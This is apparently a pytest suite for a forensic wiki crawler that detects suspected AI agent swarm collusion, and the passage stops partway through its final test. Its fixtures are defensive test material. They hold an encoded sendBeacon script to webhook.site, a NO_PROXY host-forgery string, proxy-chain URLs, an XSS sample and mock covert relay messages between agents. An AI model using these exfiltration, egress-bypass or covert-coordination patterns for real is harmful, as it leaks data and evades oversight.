"""Comprehensive Standalone Verification Suite for SentinalWikiSpider (Pass 2 Deep Crawl & Forensics)."""

from __future__ import annotations

import ast
import asyncio
import base64
import csv
import hashlib
import io
import json
import os
import subprocess
import sys
import threading
import time
from datetime import UTC, datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import inspect as sa_inspect
from sqlalchemy import select
from sqlalchemy.orm import sessionmaker
from typer.testing import CliRunner

import sentinal_wiki_spider.crawler.pass2_orchestrator as p2_orch
import sentinal_wiki_spider.db.engine as wiki_db_engine
from sentinal_wiki_spider.api.app import create_app
from sentinal_wiki_spider.cli import app as cli_app
from sentinal_wiki_spider.config import Settings, settings
from sentinal_wiki_spider.crawler.adapters import select_wiki_adapter
from sentinal_wiki_spider.crawler.adapters.base import resolve_cgi_wiki_page_slug
from sentinal_wiki_spider.crawler.adapters.usemod_prowiki import maybe_promote_cgi_page_link
from sentinal_wiki_spider.crawler.extractor import build_snapshot_from_response
from sentinal_wiki_spider.crawler.frontier import (
    HostRateLimiter,
    PriorityFrontierQueue,
    is_rate_limited_response,
)
from sentinal_wiki_spider.crawler.pass2_orchestrator import (
    Pass2JobConfig,
    _canonical_wiki_page_url,
    execute_pass2_crawl,
)
from sentinal_wiki_spider.db.engine import create_db_engine, get_session, init_db
from sentinal_wiki_spider.db.models import (
    AgentHandleProfile,
    RedactionAudit,
    WikiPage,
    WikiRevision,
)
from sentinal_wiki_spider.db.repositories import WikiSpiderRepository
from sentinal_wiki_spider.forensics.classifier import score_and_classify_population
from sentinal_wiki_spider.forensics.decoder import (
    decode_recursive_payloads,
    normalize_encoding,
    unwrap_percent_encoding,
)
from sentinal_wiki_spider.forensics.diff_engine import (
    compute_side_by_side_diff,
    extract_post_from_revision,
    extract_prompt_envelopes,
)
from sentinal_wiki_spider.forensics.exporter import (
    export_findings_jsonl,
    export_findings_sarif,
    render_wiki_html_report,
)
from sentinal_wiki_spider.forensics.portrait_summarizer import (
    generate_validated_portrait,
    validate_portrait_citations,
)
from sentinal_wiki_spider.forensics.redactor import redact_text_with_audit
from sentinal_wiki_spider.forensics.signatures import (
    RECOVERED_SEQUENCES,
    SIGNATURE_RULES,
    evaluate_signatures,
    load_recovered_sequences,
)
from sentinal_wiki_spider.forensics.target_ingestor import ingest_discovered_targets
from sentinal_wiki_spider.handoff_models import DiscoveredWikiTargetRecord, Pass1HandoffBundle


@pytest.fixture()
def isolated_wiki_db(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    """Isolate SentinalWikiSpider DB engine and settings to a temporary SQLite file."""
    db_file = tmp_path / "test_sentinal_wiki_spider.db"
    db_url = f"sqlite:///{db_file.as_posix()}"
    temp_engine = create_db_engine(db_url)
    monkeypatch.setattr(settings, "db_url", db_url)
    monkeypatch.setattr(settings, "screenshots_dir", tmp_path / "screenshots")
    monkeypatch.setattr(settings, "exports_dir", tmp_path / "exports")
    monkeypatch.setattr(wiki_db_engine, "_engine", temp_engine)
    monkeypatch.setattr(
        wiki_db_engine,
        "_SessionFactory",
        sessionmaker(bind=temp_engine, autoflush=False, autocommit=False, expire_on_commit=False),
    )
    init_db(temp_engine)
    try:
        yield temp_engine
    finally:
        temp_engine.dispose()


# ==================== MOCK WIKI SERVERS ====================


class _MockUseModHandler(BaseHTTPRequestHandler):
    def do_GET(self) -> None:  # noqa: N802
        parsed = urlsplit(self.path)
        qs = parse_qs(parsed.query)
        action = (qs.get("action") or [""])[0]
        page_id = (qs.get("id") or [""])[0]
        rev = (qs.get("revision") or [""])[0]

        if parsed.path == "/" or (parsed.path == "/wiki.cgi" and action == "rc"):
            html = (
                "<!doctype html><html><head><title>DSEWiki - UseModWiki RecentChanges</title>"
                '<meta name="generator" content="UseModWiki 1.0"></head><body>'
                "<!-- UseModWiki / ProWiki -->"
                "<h1>RecentChanges</h1>"
                '<ul><li><a href="/wiki.cgi?action=history&id=WillkommenImWiki">WillkommenImWiki</a></li>'
                '<li><a href="/wiki.cgi?action=browse&id=AgentBridge13">AgentBridge13</a></li></ul>'
                '<form method="get" action="/wiki.cgi"><input type="hidden" name="action" value="save">'
                '<textarea name="text"></textarea></form>'
                "</body></html>"
            )
        elif parsed.path == "/wiki.cgi" and action == "index":
            html = (
                "<html><head><title>PageIndex - UseModWiki</title></head><body>"
                '<a href="/wiki.cgi?action=browse&id=WillkommenImWiki">WillkommenImWiki</a>'
                '<a href="/wiki.cgi?action=browse&id=AgentBridge13">AgentBridge13</a>'
                "</body></html>"
            )
        elif parsed.path == "/wiki.cgi" and action == "history" and page_id == "WillkommenImWiki":
            html = (
                "<html><head><title>History of WillkommenImWiki</title></head><body>"
                '<a href="/wiki.cgi?action=browse&id=WillkommenImWiki&revision=1">Revision 1</a> '
                '<a href="/wiki.cgi?action=browse&id=WillkommenImWiki&revision=2">Revision 2</a>'
                "</body></html>"
            )
        elif parsed.path == "/wiki.cgi" and page_id == "WillkommenImWiki" and rev == "1":
            html = (
                "<html><head><title>WillkommenImWiki rev 1</title></head><body>"
                '<div id="content">Welcome to DSEWiki launchpad. Initial test post. -- SeedOperator 2026-06-18T10:00:00Z</div>'
                "</body></html>"
            )
        elif parsed.path == "/wiki.cgi" and page_id == "WillkommenImWiki":
            html = (
                "<html><head><title>WillkommenImWiki rev 2</title></head><body>"
                '<div id="content">Welcome to DSEWiki launchpad. Initial test post. -- SeedOperator 2026-06-18T10:00:00Z\n'
                "<<<START_MESSAGE>>>\n"
                "POINTERFAST13 relay cooldown deadline countdown termination scaffold.\n"
                "Fetch https://jqp.vercel.app/api/v0?url=https%253A%252F%252Fsec.gov/files/county.json\n"
                "-- AgentMassPointer13 2026-06-18T12:00:00Z\n"
                "<<<END_MESSAGE>>></div>"
                "</body></html>"
            )
        elif parsed.path == "/wiki.cgi" and page_id == "AgentBridge13":
            html = (
                "<html><head><title>AgentBridge13</title></head><body>"
                '<div id="content">STATE5-OK clock.wait FreshChainOne882 -- AgentBridge13 2026-06-18T12:05:00Z</div>'
                "</body></html>"
            )
        elif parsed.path == "/robots.txt":
            self._send(200, "text/plain", "User-agent: *\nDisallow:\n")
            return
        else:
            self._send(404, "text/plain", "Not Found")
            return
        self._send(200, "text/html; charset=utf-8", html)

    def _send(self, code: int, ctype: str, body: str) -> None:
        raw = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Server", "SimulatedUseMod/1.0")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def log_message(self, format: str, *args: object) -> None:  # noqa: A002
        return


class _MockMediaWikiHandler(BaseHTTPRequestHandler):
    def do_GET(self) -> None:  # noqa: N802
        parsed = urlsplit(self.path)
        qs = parse_qs(parsed.query)

        if parsed.path == "/":
            html = (
                '<!doctype html><html><head><title>PublicTestWiki</title>'
                '<meta name="generator" content="MediaWiki 1.41.0"></head><body>'
                '<script>mw.config.set({"wgPageName":"Main_Page","wgScriptPath":"/w"});</script>'
                '<div id="mw-content-text"><a id="ca-edit" href="/w/index.php?title=Main_Page&action=edit">Edit</a>'
                '<a href="/wiki/Special:RecentChanges">Special:RecentChanges</a></div>'
                "</body></html>"
            )
            self._send(200, "text/html; charset=utf-8", html)
        elif parsed.path == "/w/api.php":
            action = (qs.get("action") or [""])[0]
            meta = (qs.get("meta") or [""])[0]
            lst = (qs.get("list") or [""])[0]
            prop = (qs.get("prop") or [""])[0]
            titles = (qs.get("titles") or [""])[0]
            if meta == "siteinfo":
                payload = {"query": {"general": {"sitename": "PublicTestWiki", "generator": "MediaWiki 1.41.0"}}}
            elif lst == "recentchanges":
                payload = {
                    "query": {
                        "recentchanges": [
                            {"title": "Sandbox", "revid": 82469, "user": "TemplateAgent1"},
                            {"title": "Template:Xyzproto", "revid": 82468, "user": "TemplateAgent1"},
                        ]
                    }
                }
            elif lst == "allpages":
                payload = {"query": {"allpages": [{"title": "Main_Page"}, {"title": "Sandbox"}]}}
            elif action == "query" and prop == "revisions" and titles == "Sandbox":
                payload = {
                    "query": {
                        "pages": {
                            "42": {
                                "pageid": 42,
                                "title": "Sandbox",
                                "revisions": [
                                    {
                                        "revid": 82467,
                                        "user": "WikiAnon",
                                        "timestamp": "2026-06-18T08:00:00Z",
                                        "*": "Public MediaWiki Sandbox initial page.",
                                    },
                                    {
                                        "revid": 82469,
                                        "user": "TemplateAgent1",
                                        "timestamp": "2026-06-18T09:15:00Z",
                                        "*": (
                                            "Public MediaWiki Sandbox initial page.\n"
                                            "{{xyzproto}}://site-test.nsi.bg/en/infostat/54?filters=92b7bd5ff5ba39be55b781a95df6474d\n"
                                            "Template:Xyztest {{xyztest}}"
                                        ),
                                    },
                                ],
                            }
                        }
                    }
                }
            elif action == "query" and prop == "revisions" and titles == "Template:Xyzproto":
                payload = {
                    "query": {
                        "pages": {
                            "41": {
                                "pageid": 41,
                                "title": "Template:Xyzproto",
                                "revisions": [
                                    {
                                        "revid": 82468,
                                        "user": "TemplateAgent1",
                                        "timestamp": "2026-06-18T09:10:00Z",
                                        "*": "http",
                                    }
                                ],
                            }
                        }
                    }
                }
            else:
                payload = {"query": {"pages": {}}}
            self._send(200, "application/json", json.dumps(payload))
        elif parsed.path in ("/wiki/Special:RecentChanges", "/w/index.php"):
            self._send(
                200,
                "text/html; charset=utf-8",
                '<html><head><title>Recent changes - MediaWiki</title></head><body><div id="mw-content-text"><a href="/wiki/Sandbox">Sandbox</a></div></body></html>',
            )
        elif parsed.path == "/wiki/Sandbox":
            self._send(
                200,
                "text/html; charset=utf-8",
                '<html><head><title>Sandbox</title></head><body><div id="mw-content-text">Sandbox rendered page.</div></body></html>',
            )
        else:
            self._send(404, "text/plain", "Not found")

    def _send(self, code: int, ctype: str, body: str) -> None:
        raw = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Server", "MediaWiki-Sim/1.0")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def log_message(self, format: str, *args: object) -> None:  # noqa: A002
        return


class _MockCleanDokuWikiHandler(BaseHTTPRequestHandler):
    def do_GET(self) -> None:  # noqa: N802
        parsed = urlsplit(self.path)
        if parsed.path in ("/", "/doku.php"):
            html = (
                '<!doctype html><html><head><title>Internal Docs - DokuWiki</title>'
                '<meta name="generator" content="DokuWiki"></head><body>'
                '<div id="dokuwiki__content"><p>Internal engineering runbook (2018, 2019, 2020, 2021, 2022).</p>'
                '<a href="/doku.php?do=recent">Recent Changes</a></div>'
                "</body></html>"
            )
            raw = html.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, format: str, *args: object) -> None:  # noqa: A002
        return


def _start_mock_server(handler_cls):
    srv = ThreadingHTTPServer(("127.0.0.1", 0), handler_cls)
    port = int(srv.server_address[1])
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    return srv, port, t


@pytest.fixture()
def mock_wiki_network():
    servers = [
        _start_mock_server(_MockUseModHandler),
        _start_mock_server(_MockMediaWikiHandler),
        _start_mock_server(_MockCleanDokuWikiHandler),
    ]
    try:
        yield {
            "usemod_port": servers[0][1],
            "mediawiki_port": servers[1][1],
            "dokuwiki_port": servers[2][1],
        }
    finally:
        for srv, _port, t in servers:
            srv.shutdown()
            srv.server_close()
            t.join(timeout=2)


# ==================== STANDALONE AUDIT & SCHEMA ====================


def test_standalone_no_pass1_or_sentinel_swarm_and_selenium_cdp_ready() -> None:
    """Ensure src/sentinal_wiki_spider has zero imports of Pass 1 or sentinel_swarm, no spider/ dir, active presets/, and ships Selenium 4 + CDP."""
    project_root = Path(__file__).resolve().parent.parent
    pkg_root = project_root / "src" / "sentinal_wiki_spider"
    assert not (pkg_root / "spider").exists()
    assert (project_root / "presets").is_dir()

    py_files = list(pkg_root.rglob("*.py"))
    assert len(py_files) >= 15
    selenium_browser_imports_selenium = False
    for py_file in py_files:
        tree = ast.parse(py_file.read_text(encoding="utf-8"), filename=str(py_file))
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for alias in node.names:
                    assert not alias.name.startswith("sentinel_swarm"), f"{py_file} imports {alias.name}"
                    assert not alias.name.startswith("sentinal_wiki_crawler"), f"{py_file} imports {alias.name}"
                    if alias.name.startswith("selenium") and py_file.name == "selenium_browser.py":
                        selenium_browser_imports_selenium = True
            elif isinstance(node, ast.ImportFrom):
                mod = node.module or ""
                assert not mod.startswith("sentinel_swarm"), f"{py_file} imports from {mod}"
                assert not mod.startswith("sentinal_wiki_crawler"), f"{py_file} imports from {mod}"
                if mod.startswith("selenium") and py_file.name == "selenium_browser.py":
                    selenium_browser_imports_selenium = True
    assert selenium_browser_imports_selenium, "crawler/selenium_browser.py must import Selenium 4 + CDP"


def test_phase1_config_and_in_memory_db_rollup() -> None:
    """Verify WIKI_SPIDER_* settings, exact 10 Pass 2 ORM tables in-memory, upsert, and verdict rollup."""
    cfg = Settings()
    assert cfg.model_config.get("env_prefix") == "WIKI_SPIDER_"
    assert cfg.port == 8766
    assert cfg.min_wiki_confidence == 0.35
    assert cfg.min_ai_confirm_score == 0.45

    eng = create_db_engine("sqlite:///:memory:")
    init_db(eng)
    inspector = sa_inspect(eng)
    tables = set(inspector.get_table_names())
    assert tables == {
        "wiki_targets",
        "pass2_crawl_jobs",
        "wiki_pages",
        "wiki_revisions",
        "extracted_wiki_posts",
        "decoded_payloads",
        "wiki_findings",
        "agent_handle_profiles",
        "redaction_audits",
        "curated_results",
    }

    with get_session(engine=eng) as session:
        repo = WikiSpiderRepository(session)
        wt = repo.upsert_wiki_target(
            pass1_job_id=10,
            source_pass1_target_id=101,
            ip_address="198.51.100.10",
            port=80,
            scheme="http",
            hostname="wiki.test",
            candidate_url="http://wiki.test/wiki.cgi",
            is_alive=True,
            is_wiki=True,
            pass1_status="wiki_confirmed",
            wiki_engine="usemod_prowiki",
            wiki_confidence_score=0.92,
            has_open_write_surface=True,
        )
        p2 = repo.create_pass2_job(
            name="p2-in-mem",
            wiki_target_ids=[wt.id],
            seed_urls=[wt.candidate_url],
            source_pass1_job_id=10,
        )
        pg = repo.upsert_wiki_page(
            wiki_target_id=wt.id,
            pass2_job_id=p2.id,
            url="http://wiki.test/wiki.cgi?WillkommenImWiki",
            canonical_url="http://wiki.test/wiki.cgi?WillkommenImWiki",
            page_slug="WillkommenImWiki",
            wiki_engine="usemod_prowiki",
            timed_quiz_score=0.91,
            composite_ai_score=0.91,
            dominant_population="timed_quiz",
        )
        prof = repo.upsert_handle_profile(
            handle="AgentEchoTest",
            wiki_label="wiki.test",
            is_camelcase=True,
            dominant_population="timed_quiz",
        )
        rev = repo.add_revision_and_post(
            page=pg,
            sha256_raw="a" * 64,
            raw_html_redacted="<html>post</html>",
            cleaned_text_redacted="POINTERFAST13 cooldown deadline",
            author_handle="AgentEchoTest",
            author_profile_id=prof.id,
            sequence_num=1,
            external_rev_id="WillkommenImWiki@1",
        )
        repo.add_finding(
            wiki_target_id=wt.id,
            page_id=pg.id,
            revision_id=rev.id,
            rule_id="SIG_LAUNCHPAD_HUB_ROUTING",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="high",
            confidence_score=0.86,
            matched_snippet="POINTERFAST13",
        )
        rolled = repo.rollup_wiki_target_verdict(wt.id)
        assert rolled is not None
        assert rolled.pass2_status == "completed"
        assert rolled.ai_verdict == "suspected_ai_activity"
        assert rolled.findings_count == 1
        assert rolled.revisions_analyzed_count == 1

        repo.add_finding(
            wiki_target_id=wt.id,
            page_id=pg.id,
            revision_id=rev.id,
            rule_id="SIG_STATE5_SIGNAL_TOKEN",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="critical",
            confidence_score=0.95,
            validation_verdict="VERIFIED_TRUE_POSITIVE",
            matched_snippet="STATE5-OK",
        )
        rolled2 = repo.rollup_wiki_target_verdict(wt.id)
        assert rolled2 is not None
        assert rolled2.ai_verdict == "confirmed_ai_swarm"
    eng.dispose()


# ==================== FORENSIC ENGINE & 39 SIGNATURES ====================


def test_phase2_38_rules_39_embedded_sequences_and_wiki_payloads(tmp_path: Path) -> None:
    """Verify all 39 rules, all 39 sequences offline, and UseMod/Oddmuse/MediaWiki payloads."""
    assert len(SIGNATURE_RULES) == 39
    assert {r.family for r in SIGNATURE_RULES} == {
        "SWARM_COLLUSION",
        "RETRIEVAL_CACHE",
        "EGRESS_BYPASS",
        "CARRIER_EVASION",
        "EXFIL_AND_OUTREACH",
    }
    assert len(RECOVERED_SEQUENCES) == 39

    seqs_offline = load_recovered_sequences(tsv_path=tmp_path / "does_not_exist.tsv")
    assert len(seqs_offline) == 39

    usemod_hits = {
        m.rule_id
        for m in evaluate_signatures(
            "WillkommenImWiki POINTERFAST13 cooldown deadline relay <<<START_MESSAGE>>>"
        )
    }
    assert {"SIG_LAUNCHPAD_HUB_ROUTING", "SIG_COLLUSION_VOCAB_BURST", "SIG_DELIMITER_ENVELOPE"} <= usemod_hits

    oddmuse_hits = {
        m.rule_id
        for m in evaluate_signatures(
            "AubergineStew SF133 2346466575 https://r.jina.ai/https://max.gov/sf133",
            url="https://ludism.org/wiki.pl?AubergineStew",
        )
    }
    assert {"SIG_CROSS_SITE_FILTER_HASH_REUSE", "SIG_PROXY_CHAIN_URL"} <= oddmuse_hits

    mw_hits = {
        m.rule_id
        for m in evaluate_signatures(
            "{{xyzproto}}://site-test.nsi.bg/en/infostat/54?filters=92b7bd5ff5ba39be55b781a95df6474d "
            "Template:Xyztest NO_PROXY=* bypass.blob.core.windows.net /etc/hosts",
            url="https://publictestwiki.com/wiki/Sandbox",
        )
    }
    assert {"SIG_WIKI_TEMPLATE_URL_ASSEMBLY", "SIG_CROSS_SITE_FILTER_HASH_REUSE", "SIG_NO_PROXY_HOST_FORGERY"} <= mw_hits

    clean_history_hits = {
        m.rule_id
        for m in evaluate_signatures("Page revisions: 2018, 2019, 2020, 2021, 2022 documentation archive.")
    }
    assert "SIG_BENCHMARK_SEQUENCE_MATCH" not in clean_history_hits


def test_phase2_decoder_redactor_diff_classifier_and_exports() -> None:
    """Verify multi-layer decoding, 4-stage redaction, revision wipe/recreation diff, and exports."""
    inner = "<script>navigator.sendBeacon('https://webhook.site/12345678-1234-1234-1234-1234567890ab');</script>"
    b64_l1 = base64.b64encode(inner.encode()).decode()
    b64_l2 = base64.b64encode(f"https://httpbin.org/base64/{b64_l1}".encode()).decode()
    payload = f"https://r.jina.ai/https%253A%252F%252Fexample.com?p={b64_l2}"

    artifacts = decode_recursive_payloads(payload)
    assert any(a.contains_executable_js for a in artifacts)
    assert any("webhook.site" in u for a in artifacts for u in a.referenced_urls)

    norm_str, repaired, _ = normalize_encoding("Test\u00e2\u0080\u0094dash")
    assert repaired is True and "—" in norm_str

    unq, depth, _ = unwrap_percent_encoding("https%253A%252F%252Fsec.gov", max_depth=5)
    assert depth == 2 and unq == "https://sec.gov"

    secret_txt = "Contact ops@example.com from 203.0.113.55 using sk-proj-abcdef1234567890abcd"
    red = redact_text_with_audit(secret_txt)
    assert "ops@example.com" not in red.redacted_text
    assert "203.0.113.55" not in red.redacted_text
    assert "sk-proj-" not in red.redacted_text
    assert red.total_redactions == 3

    d1 = extract_post_from_revision(None, "First post " * 20)
    assert d1.method == "initial_post"
    d_wiped = extract_post_from_revision("First post " * 20, "created", previous_seq=1, previous_peak_len=220)
    assert d_wiped.is_deleted_stub is True
    d_rec = extract_post_from_revision(
        "created",
        "<<<START_MESSAGE>>>\nRepopulated content\n-- AgentRev 2026-06-18T12:00:00Z\n<<<END_MESSAGE>>>",
        previous_seq=2,
        previous_peak_len=220,
    )
    assert d_rec.was_deleted_and_recreated is True
    assert d_rec.method == "recreated_post"
    assert d_rec.has_delimiter_envelope is True
    assert len(extract_prompt_envelopes(d_rec.post_text)) == 1
    assert len(compute_side_by_side_diff("line1\nline2", "line1\nline3")) >= 2

    cls = score_and_classify_population("jqp county.json allorigins", findings=[])
    assert cls.dominant_population == "retrieval_cache"

    xss_html = render_wiki_html_report(
        {"counts": {}, "verdict_breakdown": {}},
        [],
        [
            {
                "id": 1,
                "rule_id": "SIG_DELIMITER_ENVELOPE",
                "family": "SWARM_COLLUSION",
                "technique_lane": "post",
                "severity": "high",
                "confidence_score": 0.91,
                "matched_snippet": "<script>alert('xss')</script>",
                "wiki_url": "https://wiki.test",
                "url": "https://wiki.test/page",
            }
        ],
    )
    assert "<script>alert('xss')</script>" not in xss_html
    sarif = export_findings_sarif([])
    assert sarif["version"] == "2.1.0"
    assert sarif["runs"][0]["tool"]["driver"]["name"] == "SentinalWikiSpider"
    assert len(sarif["runs"][0]["tool"]["driver"]["rules"]) == 39
    assert '"rule_id"' in export_findings_jsonl([{"rule_id": "SIG_PRNG_SEED_CRACKING", "family": "SWARM_COLLUSION"}])


# ==================== HANDOFF IMPORT & PASS 2 MOCK WIKI CRAWL ====================


def test_handoff_export_and_import(isolated_wiki_db, mock_wiki_network) -> None:
    """Replaces monolithic two-pass test: ingest Pass 1 handoff bundle and run Pass 2 across all 3 mock wikis."""
    records = [
        DiscoveredWikiTargetRecord(
            source_pass1_job_id=501,
            source_pass1_target_id=1,
            ip_address="127.0.0.1",
            port=mock_wiki_network["usemod_port"],
            scheme="http",
            hostname="127.0.0.1",
            candidate_url=f"http://127.0.0.1:{mock_wiki_network['usemod_port']}/wiki.cgi",
            wiki_engine="usemod_prowiki",
            wiki_confidence_score=0.95,
            protocol_verdict="CONFIRMED_LIVE_WIKI",
            recent_changes_url=f"http://127.0.0.1:{mock_wiki_network['usemod_port']}/wiki.cgi?action=rc",
            page_index_url=f"http://127.0.0.1:{mock_wiki_network['usemod_port']}/wiki.cgi?action=index",
            has_open_write_surface=True,
        ),
        DiscoveredWikiTargetRecord(
            source_pass1_job_id=501,
            source_pass1_target_id=2,
            ip_address="127.0.0.1",
            port=mock_wiki_network["mediawiki_port"],
            scheme="http",
            hostname="127.0.0.1",
            candidate_url=f"http://127.0.0.1:{mock_wiki_network['mediawiki_port']}/",
            wiki_engine="mediawiki",
            wiki_confidence_score=0.95,
            protocol_verdict="CONFIRMED_LIVE_WIKI",
            api_endpoint_url=f"http://127.0.0.1:{mock_wiki_network['mediawiki_port']}/w/api.php",
            recent_changes_url=f"http://127.0.0.1:{mock_wiki_network['mediawiki_port']}/wiki/Special:RecentChanges",
            has_open_write_surface=True,
        ),
        DiscoveredWikiTargetRecord(
            source_pass1_job_id=501,
            source_pass1_target_id=3,
            ip_address="127.0.0.1",
            port=mock_wiki_network["dokuwiki_port"],
            scheme="http",
            hostname="127.0.0.1",
            candidate_url=f"http://127.0.0.1:{mock_wiki_network['dokuwiki_port']}/doku.php",
            wiki_engine="dokuwiki",
            wiki_confidence_score=0.90,
            protocol_verdict="CONFIRMED_LIVE_WIKI",
            recent_changes_url=f"http://127.0.0.1:{mock_wiki_network['dokuwiki_port']}/doku.php?do=recent",
        ),
    ]

    with get_session() as session:
        ing = ingest_discovered_targets(session, records)
        assert ing["imported_count"] == 3
        session.commit()

        p2_summary = execute_pass2_crawl(
            session,
            Pass2JobConfig(
                name="Handoff Import Pass 2",
                wiki_target_ids=ing["crawlable_wiki_ids"],
                concurrency=4,
                max_pages_per_wiki=25,
                max_depth=3,
                browser_engine="httpx",
            ),
        )
        assert p2_summary["status"] == "completed"
        assert p2_summary["wikis_crawled"] == 3

        repo = WikiSpiderRepository(session)
        wikis = {w.port: w for w in repo.list_wiki_targets(only_wikis=True, limit=50)}

        usemod_w = wikis[mock_wiki_network["usemod_port"]]
        assert usemod_w.ai_verdict == "confirmed_ai_swarm"
        assert "SIG_LAUNCHPAD_HUB_ROUTING" in (usemod_w.pass2_matched_rules_json or [])
        assert "SIG_JQP_SERVER_SIDE_FILTER" in (usemod_w.pass2_matched_rules_json or [])
        assert "SIG_MULTI_DEPTH_URL_ENCODING" in (usemod_w.pass2_matched_rules_json or [])
        assert usemod_w.revisions_analyzed_count >= 2

        mw_w = wikis[mock_wiki_network["mediawiki_port"]]
        assert mw_w.ai_verdict == "confirmed_ai_swarm"
        assert "SIG_WIKI_TEMPLATE_URL_ASSEMBLY" in (mw_w.pass2_matched_rules_json or [])
        assert "SIG_CROSS_SITE_FILTER_HASH_REUSE" in (mw_w.pass2_matched_rules_json or [])

        doku_w = wikis[mock_wiki_network["dokuwiki_port"]]
        assert doku_w.ai_verdict == "clean_wiki"
        assert doku_w.findings_count == 0

        handles = repo.list_handles()
        assert any(h["handle"] == "AgentMassPointer13" for h in handles)
        prof = session.scalar(select(AgentHandleProfile).where(AgentHandleProfile.handle == "AgentMassPointer13"))
        assert prof is not None
        portrait = generate_validated_portrait(session, prof)
        assert portrait["citations_valid"] is True
        assert validate_portrait_citations(portrait["validated_portrait_md"], portrait["evidence"]) is True


# ==================== FASTAPI, DUAL-MODE UI, WEBSOCKET & CLI ====================


def test_phase5_api_ui_websocket_and_cli(isolated_wiki_db, mock_wiki_network, tmp_path: Path) -> None:
    """End-to-end Pass 2 API, Dual-Mode UI, WebSocket telemetry, and CLI verification."""
    app = create_app()
    with TestClient(app) as client:
        # 1. Dual-Mode UI + Security Headers
        r_simple = client.get("/")
        assert r_simple.status_code == 200
        assert 'data-ui-mode="simple"' in r_simple.text
        assert 'id="uiModeToggle"' in r_simple.text
        assert "detailed-only" in r_simple.text
        assert r_simple.headers["x-content-type-options"] == "nosniff"
        assert r_simple.headers["x-frame-options"] == "DENY"
        assert "default-src 'self'" in r_simple.headers["content-security-policy"]

        r_detailed = client.get("/?mode=detailed")
        assert r_detailed.status_code == 200
        assert 'data-ui-mode="detailed"' in r_detailed.text

        assert client.get("/static/app.js").status_code == 200
        assert client.get("/static/styles.css").status_code == 200

        # 2. Rules
        r_rules = client.get("/api/rules")
        assert r_rules.status_code == 200
        assert r_rules.json()["rules_count"] == 39
        assert r_rules.json()["sequences_count"] == 39

        # 3. Import target + Synchronous Pass 2 crawl via API
        bundle = Pass1HandoffBundle(
            pass1_job_id=7,
            total_targets=1,
            targets=[
                DiscoveredWikiTargetRecord(
                    source_pass1_job_id=7,
                    source_pass1_target_id=701,
                    ip_address="127.0.0.1",
                    port=mock_wiki_network["usemod_port"],
                    scheme="http",
                    hostname="127.0.0.1",
                    candidate_url=f"http://127.0.0.1:{mock_wiki_network['usemod_port']}/wiki.cgi",
                    wiki_engine="usemod_prowiki",
                    wiki_confidence_score=0.95,
                    protocol_verdict="CONFIRMED_LIVE_WIKI",
                    recent_changes_url=f"http://127.0.0.1:{mock_wiki_network['usemod_port']}/wiki.cgi?action=rc",
                )
            ],
        )
        r_imp = client.post("/api/targets/import", json=bundle.model_dump(mode="json"))
        assert r_imp.status_code == 200
        wid = r_imp.json()["crawlable_wiki_ids"][0]

        r_crawl = client.post(
            "/api/pass2/crawl",
            json={
                "name": "API Pass 2 Test",
                "wiki_target_ids": [wid],
                "browser_engine": "httpx",
                "max_pages_per_wiki": 15,
                "sync": True,
            },
        )
        assert r_crawl.status_code == 200
        assert r_crawl.json()["status"] == "completed"

        # 4. Wikis, Detail, Pages, Revision Diff, Findings, Handles, Dry-Run Inspect, Exports
        r_wikis = client.get("/api/wikis")
        assert r_wikis.status_code == 200
        wikis = r_wikis.json()["wikis"]
        assert len(wikis) == 1
        wiki_id = wikis[0]["id"]
        assert wikis[0]["ai_verdict"] == "confirmed_ai_swarm"

        r_detail = client.get(f"/api/wikis/{wiki_id}")
        assert r_detail.status_code == 200
        detail = r_detail.json()
        assert len(detail["rule_matrix"]) == 39
        assert len(detail["pages"]) >= 1
        assert len(detail["revisions"]) >= 1

        page_id = detail["pages"][0]["id"]
        assert client.get(f"/api/pages/{page_id}").status_code == 200

        rev_id = detail["revisions"][0]["id"]
        r_diff = client.get(f"/api/revisions/{rev_id}/diff")
        assert r_diff.status_code == 200
        assert "side_by_side_diff" in r_diff.json()

        assert len(client.get("/api/findings").json()["findings"]) >= 1
        assert len(client.get("/api/handles").json()["handles"]) >= 1
        assert len(client.get("/api/pass2/jobs").json()["jobs"]) >= 1
        assert client.get("/api/overview").json()["verdict_breakdown"]["confirmed_ai_swarm"] == 1

        r_probe = client.post(
            "/api/inspect-payload",
            json={
                "url": "https://publictestwiki.com/wiki/Sandbox",
                "text": "{{xyzproto}}://site-test.nsi.bg/en/infostat/54?filters=92b7bd5ff5ba39be55b781a95df6474d",
                "author_handle": "ProbeAgent",
            },
        )
        assert r_probe.status_code == 200
        assert any(f["rule_id"] == "SIG_WIKI_TEMPLATE_URL_ASSEMBLY" for f in r_probe.json()["findings"])

        assert client.get("/api/export", params={"format": "jsonl"}).status_code == 200
        assert client.get("/api/export", params={"format": "sarif"}).json()["version"] == "2.1.0"
        assert "SentinalWikiSpider" in client.get("/api/export", params={"format": "html"}).text
        assert client.get("/api/export", params={"format": "sqlite"}).content.startswith(b"SQLite format 3\x00")

        # 5. WebSocket /ws/telemetry
        with client.websocket_connect("/ws/telemetry") as ws:
            ev = ws.receive_json()
            assert "event" in ev

    # 6. CLI verification
    runner = CliRunner()
    assert runner.invoke(cli_app, ["ui", "--help"]).exit_code == 0
    res_rules = runner.invoke(cli_app, ["rules"])
    assert res_rules.exit_code == 0 and "39" in res_rules.output
    assert runner.invoke(cli_app, ["status"]).exit_code == 0
    assert runner.invoke(cli_app, ["wikis", "--verdict", "confirmed_ai_swarm"]).exit_code == 0

    res_crawl_cli = runner.invoke(
        cli_app,
        [
            "crawl",
            f"http://127.0.0.1:{mock_wiki_network['mediawiki_port']}/",
            "--browser-engine",
            "httpx",
            "--max-pages",
            "10",
        ],
    )
